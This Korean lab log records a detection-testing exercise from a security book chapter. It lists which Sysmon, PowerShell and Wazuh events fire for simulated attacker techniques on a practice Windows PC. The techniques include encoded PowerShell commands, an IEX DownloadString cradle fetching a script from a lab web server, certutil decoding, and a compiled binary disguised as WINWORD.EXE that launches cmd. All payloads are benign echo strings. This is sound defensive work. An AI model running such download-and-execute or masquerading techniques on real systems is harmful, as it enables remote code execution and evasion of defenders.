# REV02 5장 실측 기록

- Core 192.168.0.37, 릴리스 xocrange-core-20261206-d10e5a1, Windows 실습 PC OFFICE-WIN01(에이전트 office-win01).
- 실행 위치: Windows 화면의 관리자 PowerShell(office-win01\docker). 명령은 측정 러너(`\\host.lan\Data\m.ps1`)로 한 세션에서 실행하고 출력은 `m-out-ch5-run.txt` · `m-out-ch5-restore.txt`로 남겼다.
- 시각은 KST. Wazuh 시각은 UTC(KST−9). 실습은 2026-12-07 00:08:27~00:08:51 KST(2026-12-06 15:08:27~15:08:51 UTC).

## 기준값(00:05)

| 항목 | 값 |
|---|---|
| PowerShell | 5.1.26100.9444(Windows PowerShell) |
| 서비스 | WazuhSvc · Sysmon64 Running(Automatic) |
| 스크립트 블록 로깅 | `HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging` EnableScriptBlockLogging 1 |
| PowerShell/Operational | IsEnabled True, 최대 15 MB, 기록 1394건 |
| 실행 정책 | 다섯 범위 모두 Undefined |
| 작업 폴더 | `C:\Windows\Temp\book2_ch05` 없음 |
| csc.exe | `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe` 있음 |
| Defender | RealTimeProtectionEnabled True, IsTamperProtected True, 엔진 4.18.25080.5, 서명 1.437.1.0, MAPSReporting 2(인터넷 없음 → MAPS 실패 반복) |
| Sysmon 설정 | ProcessCreate 전부, NetworkConnect include 14개, FileCreate include 12개, DnsQuery exclude 6개 |
| 에이전트 채널 | Application · Security · System · Sysmon/Operational · PowerShell/Operational · Windows Defender/Operational |
| 실습망 | Windows(10.20.70.10) → web 10.20.32.80:8080만 허용(IPS 규칙 "inspected"). 80 · 443은 막힘. 게스트 내부 주소는 172.30.70.2 |

## 사전 확인(측정 전, 실습 아님)

- 00:07:53 office-pc(10.20.70.21)에서 `curl http://10.20.32.80:8080/book2-ch05-lab.ps1` → 404. 웹 경로 확인용. Wazuh에 31101(5) 한 건이 남았다(User-Agent curl).

## 실습 기록

| 시각 | 실습 | Windows 기록 | Wazuh |
|---|---|---|---|
| 00:08:27 | 작업 폴더 생성 · `$start` 15:08:27.373Z | Sysmon 11 23291 | 없음 |
| 00:08:27 | `-EncodedCommand` (Write-Output book2-ch05-encoded) | Sysmon 1 23293 pid 1236 · 4104 1661(복원된 문구) | 92057(12) Powershell.exe spawned a powershell process which executed a base64 encoded command |
| (같은 블록) | 독자가 입력한 인코딩 명령 블록 | 4104 1657 | 91809(10) Powershell script may be using Base64 decoding method |
| 00:08:34 | `IEX (New-Object Net.WebClient).DownloadString('http://10.20.32.80:8080/book2-ch05-lab.ps1')`(자식 PowerShell) | Sysmon 1 23351 pid 1968 · Sysmon 3 23398(172.30.70.2:50620 → 10.20.32.80:8080) · 4104 1667 | Sysmon 1 · 3 경보 없음. 4104 1667 → 91837(4) |
| 00:08:36 | (web 서버) | Apache `10.20.70.10 - - "GET /book2-ch05-lab.ps1 HTTP/1.1" 404 236 "-" "-"` | 31101(5) Web server 400 error code(agent xoc-manager), ModSecurity 920350 Host header is a numeric IP → 119671(5) |
| 00:08:40 | `powershell.exe -NoProfile -Command { $api = 'VirtualAlloc'; … }` | Sysmon 1 23401 pid 6720 `-encodedCommand … -inputFormat xml -outputFormat xml` · 4104 1678 **수준 Warning** | Sysmon 1 → 92057(12). 4104 1678 경보 없음 |
| 00:08:45 | p.b64 생성 · `certutil.exe -decode` | Sysmon 11 23417(p.b64) · Sysmon 1 23418 pid 2008 · Sysmon 11 23419(p.txt) | 92073(6) Powershell executing certutil to decode a file |
| 00:08:50 | w.cs · csc 컴파일 | Sysmon 11 23420 · Sysmon 1 23421 csc · 23424 cvtres · Sysmon 11 23426 WINWORD.EXE | 92217(6) Executable dropped in Windows root folder |
| 00:08:51 | `& "$dir\WINWORD.EXE"` | Sysmon 1 23437 WINWORD pid 7312 · Sysmon 1 23439 cmd pid 4916 | 92066(4) WINWORD.EXE binary in a suspicious location launched, 92052(4) Windows command prompt started by an abnormal process |

- 출력: `-EncodedCommand` → book2-ch05-encoded, 복원 → Write-Output book2-ch05-encoded. IEX → `Exception calling "DownloadString" with "1" argument(s): "The remote server returned an error: (404) Not Found."`, 종료 코드 1. 스크립트 블록 → book2-ch05-scriptblock VirtualAlloc. certutil → Input Length = 22, Output Length = 15, `CertUtil: -decode command completed successfully.`, p.txt 내용 book2-ch05-file, SHA256 DBF99CE9…FDB79171. csc exit 0, WINWORD.EXE 4096바이트, NotSigned. WINWORD 실행 → book2-ch05-child, exit 0.
- `$encoded` = `VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIABiAG8AbwBrADIALQBjAGgAMAA1AC0AZQBuAGMAbwBkAGUAZAA=`(REV01과 같은 값).
- 새 PowerShell마다 __PSScriptPolicyTest(Sysmon 11 23294 · 23352 · 23402) → 92213(15) 세 건. 3장 · 4장과 같은 원인.
- 실습 중 Defender 5007 332~337 → 62154(5) 여섯 건. MsMpEng가 클라우드 조회(MAPS) 실패 시각을 갱신. 탐지(1116 · 1117) 없음.

## 필드 값

| 기록 | ProcessGuid | 부모 | 그 밖 |
|---|---|---|---|
| Sysmon 1 23293 | {1b387ab5-7a6b-6b15-9403-000000000500} | 8688 powershell.exe(러너 창) | IL High, OriginalFileName PowerShell.EXE |
| Sysmon 1 23351 | {1b387ab5-7a72-6b15-9503-000000000500} | 8688 | 같은 GUID가 Sysmon 3 23398에 있다 |
| Sysmon 1 23401 | {1b387ab5-7a78-6b15-9603-000000000500} | 8688 | `-encodedCommand IAAkAGEAcABpACAAPQ…` |
| Sysmon 1 23418 | {1b387ab5-7a7d-6b15-9703-000000000500} | 8688 | certutil SHA256 3220895D…, OriginalFileName CertUtil.exe |
| Sysmon 1 23437 | {1b387ab5-7a83-6b15-9a03-000000000500} | 8688 | WINWORD.EXE SHA256 9AC30B1A…, Product -, Company - |
| Sysmon 1 23439 | {1b387ab5-7a83-6b15-9b03-000000000500} | ParentProcessGuid {…-9a03-…} = WINWORD | cmd.exe /d /c echo book2-ch05-child |

| 4104 | ScriptBlockId | ProcessId | 수준 |
|---|---|---|---|
| 1661 | 5ed9dccb-4e5d-477e-829e-13e43d32dc70 | 1236 | Verbose |
| 1667 | 1d477db4-0734-4918-92d5-ca4f1c804f52 | 1968 | Verbose |
| 1678 | 7d89efc1-a0ee-456d-abe7-a19f3c6c4bc0 | 6720 | Warning(PowerShell이 의심 문자열로 스스로 표시) |

- 4104의 ProcessId(시스템 머리글)는 PowerShell 프로세스 번호다. 1236 · 1968 · 6720이 Sysmon 1의 ProcessId와 같다.
- 4104 1678은 Warning이지만 Wazuh 경보가 없다. VirtualAlloc 문자열 규칙이 이 기록에 일치하지 않았다.
- 4104 1667(IEX)은 91837(4) "Get-Content -Stream or Invoke-Expresion". 측정 러너의 `iex (gc …)`도 같은 규칙에 걸린다(1655 · 1684).

## 원상복구 (00:10:25)

- 삭제 전: p.b64 22, p.txt 15, w.cs 315, WINWORD.EXE 4096바이트. WINWORD 프로세스 없음.
- 파일 넷 삭제 → 항목 0, 폴더 삭제 → Test-Path False.
- WazuhSvc · Sysmon64 Running, Defender IsTamperProtected True · RealTimeProtectionEnabled True, 실행 정책 모두 Undefined.

## 측정 중 사고

- 없음. WL04 녹화 뒤 키 상태를 풀고(Shift · Ctrl · Alt) 시작했다.
